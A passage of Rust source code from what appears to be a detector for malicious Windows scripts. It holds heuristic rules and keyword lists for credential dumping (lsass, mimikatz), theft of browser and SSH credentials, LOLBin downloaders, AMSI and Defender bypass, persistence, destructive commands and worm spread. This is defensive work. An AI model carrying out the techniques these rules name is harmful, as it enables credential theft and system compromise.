        if RE_DEFENDER_REG_WRITE.is_match(line_around(low, m.start(), m.end())) {
            return true;
        }
    }
    for m in RE_DEFENDER_FEATURE.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_DEFENDER_REG_WRITE.is_match(line) && RE_VALUE_ON.is_match(line) {
            return true;
        }
    }
    for m in RE_DEFENDER_ZERO_FEATURE.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_DEFENDER_REG_WRITE.is_match(line) && RE_VALUE_ZERO.is_match(line) {
            return true;
        }
    }
    for m in RE_DEFENDER_CONSENT.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_DEFENDER_REG_WRITE.is_match(line) && RE_VALUE_CONSENT.is_match(line) {
            return true;
        }
    }
    false
}

fn firewall_registry_disable(low: &str) -> bool {
    if !low.contains("enablefirewall") || !RE_POLICY_WRITE.is_match(low) {
        return false;
    }
    for m in RE_ENABLE_FIREWALL.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_POLICY_WRITE.is_match(line) && RE_VALUE_ZERO.is_match(line) {
            return true;
        }
    }
    false
}

fn browser_credential_steal(low: &str) -> bool {
    if !RE_CRED_BROWSER_FILE.is_match(low) {
        return false;
    }
    for m in RE_CRED_BROWSER_FILE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 300, 300);
        if RE_CRED_BROWSER_ACTION.is_match(window) && RE_CRED_BROWSER_DEST.is_match(window) {
            return true;
        }
    }
    false
}

fn lsass_minidump_api(low: &str) -> bool {
    if !low.contains("lsass") || !RE_CRED_MINIDUMP_WRITE.is_match(low) {
        return false;
    }
    for m in RE_CRED_MINIDUMP_WRITE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 600, 600);
        if window.contains("lsass") {
            return true;
        }
    }
    false
}

fn ssh_private_key_steal(low: &str) -> bool {
    if !RE_CRED_SSH_PATH.is_match(low) || !RE_CRED_SSH_KEY.is_match(low) {
        return false;
    }
    for m in RE_CRED_SSH_KEY.find_iter(low) {
        if low[m.end()..].starts_with(".pub") {
            continue;
        }
        let window = window_around(low, m.start(), m.end(), 300, 300);
        if RE_CRED_SSH_PATH.is_match(window)
            && RE_CRED_BROWSER_ACTION.is_match(window)
            && RE_CRED_BROWSER_DEST.is_match(window)
        {
            return true;
        }
    }
    false
}

fn gpp_cpassword_extract(low: &str) -> bool {
    if !RE_GPP_CPASSWORD.is_match(low) || !RE_GPP_TARGET.is_match(low) {
        return false;
    }
    for m in RE_GPP_CPASSWORD.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 600, 600);
        if RE_GPP_TARGET.is_match(window) {
            return true;
        }
    }
    false
}

fn collect_credentials(ctx: &Ctx<'_>) -> Vec<Hit> {
    let low: &str = ctx.compact.as_ref();
    let has_cred_gate = low.contains("lsass")
        || low.contains("comsvcs")
        || low.contains("procdump")
        || low.contains("mimikatz")
        || low.contains("sekurlsa")
        || low.contains("ntdsutil")
        || low.contains("esentutl")
        || low.contains("minidumpwritedump")
        || (low.contains("reg") && low.contains("save"));
    if !has_cred_gate && !low.contains("login data") && !low.contains("logins.json")
        && !low.contains("key4.db") && !low.contains("cookies") && !low.contains("wlan")
        && !RE_CRED_SSH_PATH.is_match(low) && !RE_GPP_CPASSWORD.is_match(low)
    {
        return Vec::new();
    }
    let mut hits = Vec::new();
    if has_cred_gate
        && (RE_CRED_COMSVCS.is_match(low)
            || RE_CRED_PROCDUMP.is_match(low)
            || RE_CRED_REG_SAVE.is_match(low)
            || RE_CRED_NTDSUTIL.is_match(low)
            || RE_CRED_MIMIKATZ.is_match(low)
            || RE_CRED_ESENTUTL.is_match(low)
            || lsass_minidump_api(low))
    {
        hits.push(hit("credential_dump"));
    }
    if browser_credential_steal(low) {
        hits.push(hit("credential_browser_steal"));
    }
    if ssh_private_key_steal(low) {
        hits.push(hit("credential_ssh_key_steal"));
    }
    if gpp_cpassword_extract(low) {
        hits.push(hit("credential_gpp_cpassword"));
    }
    if RE_CRED_WIFI_DUMP.is_match(low) {
        hits.push(hit("credential_wifi_dump"));
    }
    hits
}

fn collect_powershell(ctx: &mut Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    let url = if low.contains("http") {
        RE_URL.find(low).map(|m| m.as_str().to_string())
    } else {
        None
    };
    let has_download = RE_PS_DOWNLOAD_TOKENS.is_match(low)
        || RE_PS_DOWNLOAD_ALIASES.is_match(low)
        || (ctx.kind == "ps1" && RE_PS_DOWNLOAD_SHELL_ALIASES.is_match(low));
    if has_download && url.is_some() {
        hits.push(hit_detail(
            "ps_download",
            take_chars(url.as_deref().unwrap_or(""), 60),
        ));
    }
    if (low.contains("iex") || low.contains("invoke-expression")) && RE_IEX.is_match(low) {
        hits.push(hit("ps_iex"));
    }
    if low.contains("-w")
        || low.contains("-nop")
        || low.contains("-ep")
        || low.contains("executionpolicy")
    {
        if RE_PS_HIDDEN.is_match(low) {
            hits.push(hit("ps_hidden"));
        }
    }
    let needs_merged = low.contains("frombase64string") || low.contains("-e");
    let merged: Cow<'_, str> = if needs_merged {
        merge_concat_fragments(&ctx.text)
            .map(Cow::Owned)
            .unwrap_or(Cow::Borrowed(ctx.text.as_ref()))
    } else {
        Cow::Borrowed("")
    };
    if low.contains("frombase64string") {
        hits.push(hit("ps_frombase64"));
        for payload in base64_arguments(&merged, "frombase64string") {
            queue_decoded(&mut ctx.decoded_texts, payload);
        }
    }
    if low.contains("reflection.assembly") && RE_ASSEMBLY_LOAD.is_match(low) {
        hits.push(hit("ps_assembly_load"));
    }
    if low.contains("amsi") {
        if low.contains("amsiinitfailed") || low.contains("amsiutils") {
            hits.push(hit("ps_amsi_bypass"));
        } else if RE_AMSI_TOKEN.is_match(low) && RE_AMSI_ACTION.is_match(low) {
            hits.push(hit("ps_amsi_bypass"));
        }
    }
    if low.contains("languagemode") && RE_LANGUAGE_MODE_FULL.is_match(low) {
        hits.push(hit("ps_language_mode_bypass"));
    }
    if !hits.iter().any(|item| item.id == "ps_amsi_bypass")
        && RE_AMSI_REFLECT_TYPES.is_match(low)
        && RE_WORD_GETFIELDS.is_match(low)
        && RE_WORD_NONPUBLIC.is_match(low)
        && RE_WORD_AMSICTX.is_match(low)
    {
        hits.push(hit("ps_amsi_bypass"));
    }
    if low.contains("mppreference") {
        for m in RE_MPPREFERENCE.find_iter(low) {
            let window = window_after(low, m.start(), 400);
            if mppreference_disables(window) {
                hits.push(hit("ps_defender_exclusion"));
                break;
            }
        }
    }
    if low.contains("add-type") {
        hits.push(hit("ps_add_type"));
        if url.is_some() && has_download {
            hits.push(hit_detail(
                "ps_inline_csharp_download",
                take_chars(url.as_deref().unwrap_or(""), 60),
            ));
        }
    }
    if low.contains("marshal") {
        let has_memory = RE_MARSHAL_MEMORY.is_match(low);
        let has_copy = RE_MARSHAL_COPY.is_match(low);
        let has_exec = RE_MARSHAL_EXEC.is_match(low);
        let has_pointer = RE_MARSHAL_PTR.is_match(low);
        if has_exec && (has_memory || has_copy || has_pointer) {
            hits.push(hit("ps_marshal_shellcode"));
        }
    }
    if process_injection_code(low) {
        hits.push(hit("ps_process_injection"));
    }
    // -EncodedCommand：接受 PowerShell 实际支持的全部前缀简写（-e/-en/-ec/-enc/
    // -encoded...）；合并拼接片段后逐条解码（最多 4 条、排队 2 段），避免第一条
    // 是良性编码命令时漏掉后面的恶意命令。
    if low.contains("-e") {
        let mut seen = 0usize;
        for caps in RE_ENCODED_CMD.captures_iter(&merged) {
            let Some(blob) = caps.get(1) else {
                continue;
            };
            if seen == 0 {
                hits.push(hit_detail(
                    "ps_encoded_command",
                    format!("{} 字符", blob.as_str().chars().count()),
                ));
            }
            queue_decoded(&mut ctx.decoded_texts, payload_text(blob.as_str()));
            seen += 1;
            if seen >= 4 {
                break;
            }
        }
        if seen < 4 {
            for caps in RE_ENCODED_VAR.captures_iter(&merged) {
                let Some(var) = caps.get(1) else {
                    continue;
                };
                for blob in variable_base64_assignments(&merged, var.as_str()) {
                    if seen == 0 {
                        hits.push(hit_detail(
                            "ps_encoded_command",
                            format!("变量 ${}", var.as_str()),
                        ));
                    }
                    queue_decoded(&mut ctx.decoded_texts, payload_text(&blob));
                    seen += 1;
                    if seen >= 4 {
                        break;
                    }
                }
                if seen >= 4 {
                    break;
                }
            }
        }
    }
    hits
}

fn collect_downloaders(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    let url = if low.contains("http") {
        RE_URL.find(low).map(|m| m.as_str().to_string())
    } else {
        None
    };
    let url_text = url.as_deref().unwrap_or("");
    if low.contains("certutil") {
        if RE_CERT_URL.is_match(low) && !url_text.is_empty() {
            hits.push(hit_detail("certutil_download", take_chars(url_text, 60)));
        } else if RE_CERT_DECODE.is_match(low) {
            hits.push(hit("lolbin_certutil_decode"));
        }
    }
    if low.contains("bitsadmin") && RE_BITS_TRANSFER.is_match(low) && !url_text.is_empty() {
        hits.push(hit_detail("bitsadmin_download", take_chars(url_text, 60)));
    }
    if RE_BITS_NOTIFY.is_match(low) {
        hits.push(hit("bitsadmin_notify_exec"));
    }
    if low.contains("mshta") && (!url_text.is_empty() || RE_HTA_OR_PROTO.is_match(low)) {
        hits.push(hit("mshta_remote"));
    }
    if low.contains("regsvr32") && (RE_REGSVR_REMOTE.is_match(low) || low.contains("scrobj.dll")) {
        hits.push(hit("regsvr32_remote"));
    }
    if low.contains("msiexec") && !url_text.is_empty() && RE_MSI_REMOTE.is_match(low) {
        hits.push(hit_detail("msi_remote", take_chars(url_text, 60)));
    }
    if low.contains("rundll32") && RE_RUNDLL32_SCRIPT.is_match(low) {
        hits.push(hit("rundll32_script_host"));
    }
    if RE_WMIC_XSL.is_match(low) {
        hits.push(hit("lolbin_wmic_xsl"));
    }
    if RE_HTTP_OBJECT.is_match(low) && RE_HTTP_METHOD.is_match(low) {
        hits.push(hit("http_object"));
    }
    if low.contains("adodb.stream")
        && (low.contains("savetofile") || low.contains("write"))
        && RE_STREAM_WRITE.is_match(low)
        && RE_STREAM_PATH.is_match(low)
    {
        hits.push(hit("stream_save"));
    }
    let user_writable = RE_USER_WRITABLE.is_match(low);
    if !url_text.is_empty() && user_writable {
        for m in RE_URL.find_iter(low) {
            let window = window_around(low, m.start(), m.end(), 160, 240);
            if RE_USER_WRITABLE.is_match(window) && RE_DOWNLOAD_ACTION.is_match(window) {
                hits.push(hit("download_exec_temp"));
                break;
            }
        }
    }
    const INTERPRETERS: &[&str] = &[
        "cmd.exe",
        "powershell.exe",
        "pwsh.exe",
        "wscript.exe",
        "cscript.exe",
        "conhost.exe",
        "rundll32.exe",
        "regsvr32.exe",
        "mshta.exe",
    ];
    if user_writable {
        for m in RE_EXEC_PRIMITIVE.find_iter(low) {
            // 同一条逻辑命令行内配对“执行原语 + 用户可写目标”，避免相邻无关行
            //（生成的临时 VBS 与后续 Start-Process -Verb RunAs）跨行误报。
            let window = line_around(low, m.start(), m.end());
            if !RE_USER_WRITABLE.is_match(window) {
                continue;
            }
            if let Some(target) = RE_TEMP_TARGET.find_iter(window).find(|tm| {
                let name = tm.as_str().to_lowercase();
                !INTERPRETERS.contains(&name.as_str())
            }) {
                hits.push(hit_detail("execute_user_temp", target.as_str()));
                break;
            }
        }
    }
    if RE_HIDDEN_EXEC_RUN.is_match(low)
        || RE_HIDDEN_EXEC_WINDOW.is_match(low)
        || RE_HIDDEN_EXEC_START.is_match(low)
    {
        hits.push(hit("hidden_execution"));
    }
    hits
}

fn wmi_event_persistence(low: &str) -> bool {
    if low.contains("register-wmievent") {
        return true;
    }
    let has_class = low.contains("__eventfilter")
        || low.contains("commandlineeventconsumer")
        || low.contains("activescripteventconsumer")
        || low.contains("__filtertoconsumerbinding");
    has_class && RE_WMI_PERSIST_ACTION.is_match(low)
}

fn screensaver_persistence(low: &str) -> bool {
    if !RE_SCRNSAVE.is_match(low) || !RE_DESKTOP_PATH.is_match(low) {
        return false;
    }
    for m in RE_DESKTOP_PATH.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 260, 260);
        if RE_SCRNSAVE.is_match(window)
            && (RE_REG_WRITE.is_match(window) || RE_REG_SETVALUE.is_match(window))
        {
            return true;
        }
    }
    false
}

fn rdp_enable(low: &str) -> bool {
    if !RE_RDP_DENY.is_match(low) || !RE_RDP_FIREWALL_OPEN.is_match(low) {
        return false;
    }
    for m in RE_RDP_DENY.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 240, 240);
        if RE_VALUE_ZERO.is_match(window)
            && (RE_REG_WRITE.is_match(window) || RE_REG_SETVALUE.is_match(window))
        {
            return true;
        }
    }
    false
}

fn explorer_run_persistence(low: &str) -> bool {
    if !RE_EXPLORER_RUN.is_match(low) {
        return false;
    }
    for m in RE_EXPLORER_RUN.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 220, 220);
        if RE_REG_WRITE.is_match(window) || RE_REG_SETVALUE.is_match(window) {
            return true;
        }
    }
    false
}

fn com_hijack(low: &str) -> bool {
    if !RE_COM_CLSID.is_match(low) || !RE_COM_SERVER_KEY.is_match(low) {
        return false;
    }
    for m in RE_COM_CLSID.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 300, 420);
        if RE_COM_SERVER_KEY.is_match(window)
            && RE_COM_WRITE.is_match(window)
            && RE_COM_SUSPICIOUS_TARGET.is_match(window)
        {
            return true;
        }
    }
    false
}

fn accessibility_backdoor(low: &str) -> bool {
    if !RE_ACCESSIBILITY_TARGET.is_match(low) {
        return false;
    }
    for m in RE_ACCESSIBILITY_TARGET.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 260, 260);
        if RE_ACCESSIBILITY_COPY_ACTION.is_match(window) && RE_ACCESSIBILITY_SOURCE.is_match(window) {
            return true;
        }
    }
    false
}

fn uac_registry_disable(low: &str) -> bool {
    if !RE_POLICY_WRITE.is_match(low) {
        return false;
    }
    for m in RE_UAC_VALUE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 240, 240);
        if RE_UAC_PATH.is_match(window)
            && RE_POLICY_WRITE.is_match(window)
            && RE_VALUE_ZERO.is_match(window)
        {
            return true;
        }
    }
    false
}

fn office_startup_persistence(low: &str) -> bool {
    if !RE_OFFICE_STARTUP_PATH.is_match(low) {
        return false;
    }
    for m in RE_OFFICE_STARTUP_PATH.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_STARTUP_ACTION.is_match(line)
            || contains_any(line, &["saveas", "outfile", "robocopy"])
        {
            return true;
        }
    }
    false
}

fn installutil_uac_bypass(low: &str) -> bool {
    if !RE_INSTALLUTIL.is_match(low) {
        return false;
    }
    for m in RE_INSTALLUTIL.find_iter(low) {
        let line = line_around(low, m.start(), m.end());
        if RE_INSTALLUTIL_CONSOLE_OFF.is_match(line)
            && !line.contains("logtoconsole=true")
            && RE_INSTALLUTIL_SWITCH_U.is_match(line)
        {
            return true;
        }
    }
    false
}

fn lsa_ppl_disable(low: &str) -> bool {
    if !RE_LSA_PPL_VALUE.is_match(low) || !RE_LSA_PATH.is_match(low) {
        return false;
    }
    for m in RE_LSA_PPL_VALUE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 240, 240);
        if RE_LSA_PATH.is_match(window)
            && (RE_POLICY_WRITE.is_match(window) || RE_REG_SETVALUE.is_match(window))
            && RE_VALUE_ZERO.is_match(window)
        {
            return true;
        }
    }
    false
}

fn powershell_logging_disable(low: &str) -> bool {
    if !RE_PS_LOG_VALUE.is_match(low) || !RE_PS_LOG_PATH.is_match(low) {
        return false;
    }
    for m in RE_PS_LOG_VALUE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 220, 220);
        if RE_PS_LOG_PATH.is_match(window)
            && (RE_POLICY_WRITE.is_match(window) || RE_REG_SETVALUE.is_match(window))
            && RE_VALUE_ZERO.is_match(window)
        {
            return true;
        }
    }
    false
}

const INJECTION_PRIMITIVES: &[&str] = &[
    "openprocess",
    "virtualallocex",
    "writeprocessmemory",
    "createremotethread",
    "rtlcreateuserthread",
    "ntcreatethread",
    "queueuserapc",
    "setthreadcontext",
    "ntmapviewofsection",
    "ntunmapviewofsection",
    "ntallocatevirtualmemory",
    "ntwritevirtualmemory",
    "ntprotectvirtualmemory",
];

fn process_injection_code(low: &str) -> bool {
    let mut found = 0usize;
    for token in INJECTION_PRIMITIVES {
        if low.contains(token) {
            found += 1;
            if found >= 3 {
                return true;
            }
        }
    }
    false
}

fn registry_hijack(low: &str) -> bool {
    if !RE_REG_WRITE.is_match(low) {
        return false;
    }
    for m in RE_WINLOGON_PATH.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 260, 260);
        if RE_REG_WRITE.is_match(window) && RE_WINLOGON_VALUE.is_match(window) {
            return true;
        }
    }
    for m in RE_APPINIT.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 260, 260);
        if RE_REG_WRITE.is_match(window) {
            return true;
        }
    }
    for m in RE_IFEO_PATH.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 300, 300);
        if RE_REG_WRITE.is_match(window) && RE_IFEO_DEBUGGER.is_match(window) {
            return true;
        }
    }
    false
}

fn shortcut_lnk_persistence(low: &str) -> bool {
    if !low.contains("createshortcut") {
        return false;
    }
    for m in RE_SHORTCUT_CREATE.find_iter(low) {
        let window = window_around(low, m.start(), m.end(), 1200, 1200);
        if !RE_SHORTCUT_SAVE.is_match(window) {
            continue;
        }
        if RE_SHORTCUT_TARGET.is_match(window) || RE_SHORTCUT_ARGS.is_match(window) {
            return true;
        }
    }
    false
}

fn collect_persistence(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    let writes_registry = RE_REG_WRITE.is_match(low);
    if low.contains("currentversion") && writes_registry {
        if let Some(run_key) = RE_RUN_KEY.find(low) {
            hits.push(hit("persist_run_key"));
            let near = window_around(low, run_key.start(), run_key.end(), 320, 320);
            let full_text_script_target = RE_USERS_WRITABLE.is_match(low)
                && RE_SCRIPT_EXT.is_match(low)
                && RE_COPY_ACTION.is_match(low);
            if RE_RUN_KEY_SUSPICIOUS.is_match(near) || full_text_script_target {
                hits.push(hit("persist_run_key_suspicious"));
            }
        }
    }
    if low.contains("startup") {
        if let Some(startup) = RE_STARTUP_PATH.find(low) {
            if contains_any(
                low,
                &[
                    "copy", "xcopy", "move", ".lnk", "set-content", "out-file", "add-content",
                ],
            ) && RE_STARTUP_ACTION.is_match(low)
            {
                hits.push(hit("persist_startup_copy"));
                if RE_HIDDEN_ATTR.is_match(low) {
                    hits.push(hit("persist_startup_hidden"));
                }
            }
            let _ = startup;
        }
    }
    if shortcut_lnk_persistence(low) {
        hits.push(hit("persist_shortcut_lnk"));
    }
    if RE_SC_CREATE.is_match(low)
        && RE_BINPATH.is_match(low)
        && RE_SERVICE_SUSPICIOUS.is_match(low)
    {
        hits.push(hit("persist_service_create"));
    }
    if wmi_event_persistence(low) {
        hits.push(hit("persist_wmi_event"));
    }
    if registry_hijack(low) {
        hits.push(hit("persist_registry_hijack"));
    }
    if accessibility_backdoor(low) {
        hits.push(hit("persist_accessibility_backdoor"));
    }
    if explorer_run_persistence(low) {
        hits.push(hit("persist_explorer_run"));
    }
    if com_hijack(low) {
        hits.push(hit("persist_com_hijack"));
    }
    if screensaver_persistence(low) {
        hits.push(hit("persist_screensaver"));
    }
    if office_startup_persistence(low) {
        hits.push(hit("persist_office_startup"));
    }
    hits
}

fn collect_destructive(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if (low.contains("vssadmin") || low.contains("shadowcopy"))
        && low.contains("delete")
        && RE_SHADOW_DELETE.is_match(low)
    {
        hits.push(hit("destroy_shadow_copies"));
    }
    if low.contains("bcdedit") && RE_BCDEDIT_SABOTAGE.is_match(low) {
        hits.push(hit("destroy_boot_config"));
    }
    if low.contains("format ")
        || low.contains("format.com")
        || low.contains("diskpart")
        || low.contains("cipher")
        || low.contains("wbadmin")
    {
        let diskpart_clean = low.contains("diskpart") && RE_DISKPART_CLEAN.is_match(low);
        if diskpart_clean || RE_DISK_FORMAT.is_match(low) {
            hits.push(hit("destroy_disk_format"));
        }
    }
    if contains_any(
        low,
        &["deletefolder", "remove-item", "rmdir", "rd ", "rd/", "del ", "erase "],
    ) {
        let mut system_hit = false;
        let mut mass_hit = false;
        for m in RE_DELETE_CMD.find_iter(low) {
            let cmd = m.as_str();
            let raw_segment = window_after(low, m.start(), 220);
            let segment = RE_SEGMENT_SPLIT
                .split(raw_segment)
                .next()
                .unwrap_or(raw_segment);
            if matches!(cmd, "del" | "erase" | "rd" | "rmdir") && !RE_RECURSIVE_SWITCH.is_match(segment)
            {
                continue;
            }
            if cmd == "remove-item" && !segment.contains("-recurse") {
                continue;
            }
            if RE_SYSTEM_DELETE_TARGET.is_match(segment) {
                system_hit = true;
            }
            if RE_WIPE_DELETE_TARGET.is_match(segment) || system_hit {
                mass_hit = true;
            }
            if system_hit && mass_hit {
                break;
            }
        }
        if system_hit {
            hits.push(hit("destroy_system_folder"));
        }
        if mass_hit {
            hits.push(hit("destroy_mass_delete"));
        }
    }
    if low.contains("user") {
        if RE_ACCOUNT_ADD.is_match(low) {
            hits.push(hit("account_add"));
        }
        if RE_ACCOUNT_PASSWORD.is_match(low) && !RE_ACCOUNT_PASSWORD_FLAG.is_match(low) {
            hits.push(hit("account_password_set"));
        }
    }
    if (low.contains("localgroup") || low.contains("add-localgroupmember"))
        && RE_LOCALGROUP_ADMIN.is_match(low)
    {
        hits.push(hit("account_privilege_add"));
    }
    hits
}

fn collect_defense_evasion(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if RE_AV_DISABLE.is_match(low) {
        hits.push(hit("defense_av_disable"));
    } else if low.contains("taskkill") && RE_AV_TASKKILL.is_match(low) {
        hits.push(hit("defense_av_disable"));
    }
    if (low.contains("reg delete") || low.contains("regdelete"))
        && low.contains("currentversion")
        && RE_AV_STOP.is_match(low)
        && RE_AV_RUN_KEY.is_match(low)
        && RE_AV_PRODUCT.is_match(low)
    {
        hits.push(hit("defense_av_registry_delete"));
    }
    if low.contains("netsh") && RE_NETSH_FIREWALL.is_match(low) {
        hits.push(hit("defense_firewall_disable"));
    }
    if low.contains("set-netfirewallprofile") && RE_NETFW_FALSE.is_match(low) {
        hits.push(hit("defense_firewall_disable"));
    }
    if firewall_registry_disable(low) {
        hits.push(hit("defense_firewall_disable"));
    }
    if defender_registry_tamper(low) {
        hits.push(hit("defense_defender_registry"));
    }
    if uac_registry_disable(low) {
        hits.push(hit("defense_uac_registry_disable"));
    }
    if lsa_ppl_disable(low) {
        hits.push(hit("defense_lsa_ppl_disable"));
    }
    if powershell_logging_disable(low) {
        hits.push(hit("defense_powershell_logging_disable"));
    }
    if RE_MPCMD_DEF_REMOVE.is_match(low) {
        hits.push(hit("defense_defender_definitions_remove"));
    }
    if contains_any(
        low,
        &[
            "disabletaskmgr",
            "disableregistrytools",
            "disablecmd",
            "nofolderoptions",
            "hidefileext",
            "norun",
            "nodriveautorun",
        ],
    ) && RE_POLICY_SABOTAGE.is_match(low)
        && RE_POLICY_WRITE.is_match(low)
    {
        hits.push(hit("defense_policy_sabotage"));
    }
    if (low.contains("wevtutil") || low.contains("clear-eventlog"))
        && RE_WEVTUTIL_CLEAR.is_match(low)
    {
        hits.push(hit("defense_wevtutil_clear"));
    }
    if (low.contains("eventlog") || low.contains("wevtutil"))
        && RE_EVENTLOG_DISABLE.is_match(low)
    {
        hits.push(hit("defense_eventlog_disable"));
    }
    if rdp_enable(low) {
        hits.push(hit("defense_rdp_enable"));
    }
    if low.contains("taskkill") {
        let mut critical: Vec<&str> = RE_TASKKILL_CRITICAL
            .captures_iter(low)
            .filter_map(|caps| caps.get(1).map(|m| m.as_str()))
            .collect();
        critical.sort_unstable();
        critical.dedup();
        let mut core: Vec<&str> = RE_TASKKILL_CRITICAL_CORE
            .captures_iter(low)
            .filter_map(|caps| caps.get(1).map(|m| m.as_str()))
            .collect();
        core.sort_unstable();
        core.dedup();
        if !core.is_empty() {
            hits.push(hit_detail(
                "defense_process_kill_critical",
                format!("{} 个核心系统进程", core.len()),
            ));
        } else if critical.len() >= 2 {
            hits.push(hit_detail(
                "defense_process_kill_critical",
                format!("{} 个系统进程", critical.len()),
            ));
        }
    }
    if low.contains("stop-process") {
        if let Some(caps) = RE_STOP_CRITICAL.captures(low) {
            let name = caps.get(1).map(|m| m.as_str()).unwrap_or("");
            hits.push(hit_detail(
                "defense_process_kill_critical",
                format!("Stop-Process {name}"),
            ));
        }
    }
    if (low.contains("attrib") || low.contains("setfileattr"))
        && RE_ATTR_HIDDEN.is_match(low)
    {
        hits.push(hit("hidden_files_attr"));
    }
    hits
}

fn collect_worm(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if low.contains("outlook.application")
        && RE_OUTLOOK_RECIPIENTS.is_match(low)
        && RE_OUTLOOK_SEND.is_match(low)
    {
        hits.push(hit("email_worm_outlook"));
    }
    let has_self_ref_tokens =
        low.contains("scriptfullname") || low.contains("scriptname") || low.contains("%0") || low.contains("myinvocation");
    let self_ref = if has_self_ref_tokens { RE_SELF_REF.find(low) } else { None };
    let has_copy_tokens = contains_any(
        low,
        &[".copy", "filecopy", "copyfile", "readall", "getfile"],
    );
    let copy_self = if has_copy_tokens { RE_COPY_SELF.find(low) } else { None };
    let infect = if low.contains("opentextfile") || low.contains("createfile") || low.contains("write") {
        RE_INFECT.find(low)
    } else {
        None
    };
    let ext_filter = if self_ref.is_some() || copy_self.is_some() {
        RE_WORM_EXT_FILTER.find(low)
    } else {
        None
    };
    let copy_self_evidence = RE_COPY_SELF_EVIDENCE.find(low);
    let script_ext_write = RE_SCRIPT_EXT_WRITE.find(low);
    if self_ref.is_some()
        && copy_self_evidence.is_some()
        && (infect.is_some() || ext_filter.is_some() || script_ext_write.is_some())
    {
        hits.push(hit("worm_self_replication"));
    }
    // 必须证明「磁盘枚举循环体内」确实在复制/写入自身或 AutoRun/可执行
    // 载荷，不能把全脚本任意位置的 ReadAll/write 与 DriveType 拼在一起。
    if contains_any(low, &[".drives", "drivetype", "get-psdrive", "driveletter"]) {
        if let Some(m) = RE_DRIVE_ENUM.find(low) {
            let window = window_after(low, m.start(), 2000);
            if RE_DRIVE_WRITE.is_match(window) && RE_DRIVE_SPREAD_TARGET.is_match(window) {
                hits.push(hit("worm_drive_spread"));
            }
        }
    }
    // 文件感染必须能证明「读写的源是脚本自身」，普通脚本生成 .vbs 不再误报。
    if (low.contains("opentextfile") || low.contains("openfile"))
        && self_ref.is_some()
        && RE_WORM_FILE_WRITE.is_match(low)
    {
        hits.push(hit("worm_file_infection"));
    }
    if low.contains("script.ini") && low.contains("mirc") && RE_MIRC_DCC.is_match(low) {
        hits.push(hit("worm_mirc_spread"));
    }
    if low.contains("autorun.inf") && RE_AUTORUN_MARKER.is_match(low) {
        hits.push(hit("worm_autorun_inf"));
    }
    if (low.contains("classes\\")
        || low.contains("shell\\open")
        || low.contains("hkcr")
        || low.contains("hkey_classes_root"))
        && RE_ASSOC_COMMAND.is_match(low)
        && RE_REG_WRITE.is_match(low)
    {
        if let Some(m) = RE_ASSOC_PROGID.find(low) {
            let progid = m.as_str();
            let script_class = progid.contains("vbsfile")
                || progid.contains("jsfile")
                || progid.contains("jsefile")
                || progid.contains("wsffile");
            // vbs/js 自身的 open 命令写回系统脚本宿主（CScript/WScript）
            // 属于安装/修复动作；只有改成 powershell/远程/用户目录等异常
            // 目标才算劫持。
            let suspicious = if script_class {
                let line_start = low[..m.start()].rfind('\n').map(|i| i + 1).unwrap_or(0);
                let line_end = low[m.end()..]
                    .find('\n')
                    .map(|i| m.end() + i)
                    .unwrap_or(low.len());
                RE_ASSOC_SUSPICIOUS_VALUE.is_match(&low[line_start..line_end])
            } else {
                true
            };
            if suspicious {
                hits.push(hit("file_association_hijack"));
            }
        }
    }
    if ctx.kind == "bat" && low.contains("echo") {
        let mut writes = 0usize;
        for m in RE_BAT_ECHO_WRITE.find_iter(low) {
            if RE_BAT_ECHO_MALICIOUS.is_match(m.as_str()) {
                writes += 1;
            }
        }
        if writes >= 2 {
            hits.push(hit_detail("script_writes_script", format!("{writes} 处")));
        }
    }
    hits
}

fn collect_browser(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if !low.contains("window.open") && !low.contains("openwindow") {
        return hits;
    }
    let positions: Vec<usize> = RE_BROWSER_POPUP.find_iter(low).map(|m| m.start()).collect();
    let popups = positions.len();
    if popups < 1 {
        return hits;
    }
    // 弹窗风暴必须是同一小段代码里密集打开 4 个以上窗口，或循环调用
    // window.open；大型前端 bundle 全文零散 window.open 或相邻设置页
    // 打开函数不算风暴。
    let dense = positions.windows(4).any(|w| w[3] - w[0] <= 1500);
    let loop_popups = RE_BROWSER_LOOP.is_match(low);
    if !(dense || loop_popups) {
        return hits;
    }
    let favorite = RE_BROWSER_FAVORITE.is_match(low);
    let keyboard = RE_BROWSER_KEYBOARD.is_match(low);
    let onunload = RE_BROWSER_UNLOAD_POPUP.is_match(low);
    if favorite || keyboard || onunload {
        hits.push(hit_detail("browser_prank", format!("window.open/openWindow x{popups}")));
    }
    hits.push(hit_detail("browser_popup_storm", format!("window.open/openWindow x{popups}")));
    if keyboard {
        hits.push(hit("browser_key_intercept"));
    }
    if favorite {
        hits.push(hit("browser_favorite"));
    }
    hits
}

fn collect_misc(ctx: &Ctx<'_>) -> Vec<Hit> {
